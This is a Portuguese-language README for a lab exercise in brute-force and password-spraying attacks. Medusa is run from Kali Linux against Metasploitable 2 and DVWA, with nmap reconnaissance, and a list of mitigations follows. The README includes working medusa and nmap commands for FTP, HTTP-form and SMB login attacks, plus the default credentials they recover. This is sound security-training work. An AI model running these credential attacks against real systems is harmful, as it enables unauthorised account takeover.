# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

> **Aviso Legal:** Este projeto foi desenvolvido exclusivamente para fins educacionais e de auditoria de segurança em um ambiente de laboratório isolado e controlado. Não utilize as técnicas ou ferramentas aqui descritas contra sistemas sem autorização prévia e explícita.

## 1. Visão Geral

Este repositório documenta a execução prática de testes de intrusão focados em **ataques de força bruta (Brute Force)** e **Password Spraying** utilizando a ferramenta **Medusa** no **Kali Linux** contra ambientes propositalmente vulneráveis (**Metasploitable 2** e **DVWA**).

O objetivo é analisar o comportamento desses vetores de ataque em diferentes protocolos de rede (FTP, HTTP e SMB), validar falhas de controle de acesso e propor contramedidas defensivas aplicáveis a ambientes corporativos.

---

## 2. Arquitetura do Laboratório

O ambiente foi virtualizado utilizando o **Oracle VirtualBox** configurado em modo **Rede Interna / Host-Only**, garantindo o isolamento completo em relação à rede externa.

| Máquina Virtual | Sistema Operacional | Função | Endereço IP |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Execução de reconhecimento e testes de intrusão | `192.168.56.101` |
| **Alvo** | Metasploitable 2 | Servidor vulnerável (FTP, SMB, DVWA) | `192.168.56.102` |

---

## 3. Reconhecimento Inicial

Antes da execução dos testes de autenticação, realizou-se o mapeamento de portas e identificação de versões de serviços ativos no alvo por meio do **Nmap**:

```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```

* **Porta 21 (FTP):** vsftpd 2.3.4
* **Porta 80 (HTTP):** Apache httpd (hospedando a aplicação DVWA)
* **Portas 139/445 (SMB):** Samba smbd 3.X

---

## 4. Cenários de Teste Executados

### 4.1. Força Bruta no Serviço FTP
Testou-se a combinação de listas de usuários e senhas contra o serviço FTP do Metasploitable 2 utilizando o módulo `ftp` do Medusa.

**Comando executado:**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

**Parâmetros:**
* `-h`: Endereço IP do host alvo.
* `-U` / `-P`: Caminhos para as wordlists de usuários e senhas.
* `-M`: Módulo de protocolo utilizado (`ftp`).
* `-t`: Número de threads simultâneas.

**Resultado e validação:**
* Credencial identificada: `msfadmin:msfadmin`
* Acesso validado via cliente padrão: `ftp 192.168.56.102`

![Evidência FTP](images/02-medusa-ftp.png)

---

### 4.2. Automação de Tentativas em Formulário Web (DVWA)
Para auditar o formulário de autenticação da aplicação **DVWA** (configurada no nível de segurança *Low*), extraiu-se o identificador de sessão (`PHPSESSID`) e a estrutura dos parâmetros da requisição HTTP.

**Comando executado:**
```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m COOKIE:"PHPSESSID=[SEU_SESSION_ID]; security=low"
```

**Resultado e validação:**
* Credencial identificada: `admin:password`

![Evidência DVWA](images/03-medusa-dvwa.png)

---

### 4.3. Enumeração de Usuários e Password Spraying em SMB
Para mitigar o risco de bloqueio de contas (*Account Lockout*), empregou-se a técnica de **Password Spraying** (testar uma única senha comum contra múltiplos usuários válidos) após a enumeração prévia de contas via SMB utilizando o script NSE do Nmap.

**1. Enumeração de usuários:**
```bash
nmap -p 139,445 --script smb-enum-users 192.168.56.102
```
*(Alternativamente, pode-se utilizar o script auxiliar disponível em `scripts/enum_smb_users.sh`).*

**2. Execução do Password Spraying com Medusa:**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt
```
* `-p`: Define uma única senha fixa para ser testada contra toda a lista de usuários.
* `-M smbnt`: Módulo destinado à autenticação SMB/Windows.

**Resultado e validação:**
* Acesso validado via cliente SMB: `smbclient //192.168.56.102/tmp -U msfadmin`

![Evidência SMB](images/04-medusa-smb.png)

---

## 5. Medidas de Mitigação e Contramedidas

Com base nas vulnerabilidades exploradas durante os testes, recomendam-se as seguintes práticas de endurecimento (*hardening*) para ambientes de produção:

1. **Política de Complexidade de Senhas:** Exigir senhas fortes (mínimo de 12 caracteres, combinando letras maiúsculas, minúsculas, números e caracteres especiais) e remover credenciais padrão de fábrica antes da implantação.
2. **Bloqueio de Conta e Limitação de Taxa (Rate Limiting):** Configurar políticas de bloqueio temporário após um limite definido de falhas consecutivas e aplicar atrasos progressivos entre tentativas de autenticação.
3. **Autenticação Multifator (MFA):** Implementar um segundo fator de verificação (TOTP ou chaves criptográficas) para mitigar o risco de comprometimento exclusivo de senhas.
4. **Sistemas de Prevenção de Intrusão (IPS):** Utilizar ferramentas baseadas em host, como o **Fail2Ban**, para monitorar registros de autenticação (FTP, SSH, HTTP) e bloquear automaticamente endereços IP que apresentem comportamento anômalo.
5. **Substituição de Protocolos Inseguros:** Desativar serviços que trafegam credenciais em texto claro (FTP e HTTP) em favor de protocolos criptografados (**SFTP** e **HTTPS**), além de restringir o tráfego SMB por meio de regras de firewall e segmentação de rede.
6. **Proteção contra Automação Web:** Implementar tokens anti-CSRF dinâmicos por requisição e desafios CAPTCHA após falhas consecutivas de login.

---

## 6. Referências Técnicas

* [Medusa Parallel Network Login Auditor - Repositório Oficial](https://github.com/jmk-foofus/medusa)
* [Kali Linux Official Documentation](https://www.kali.org/docs/)
* [OWASP Foundation - Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
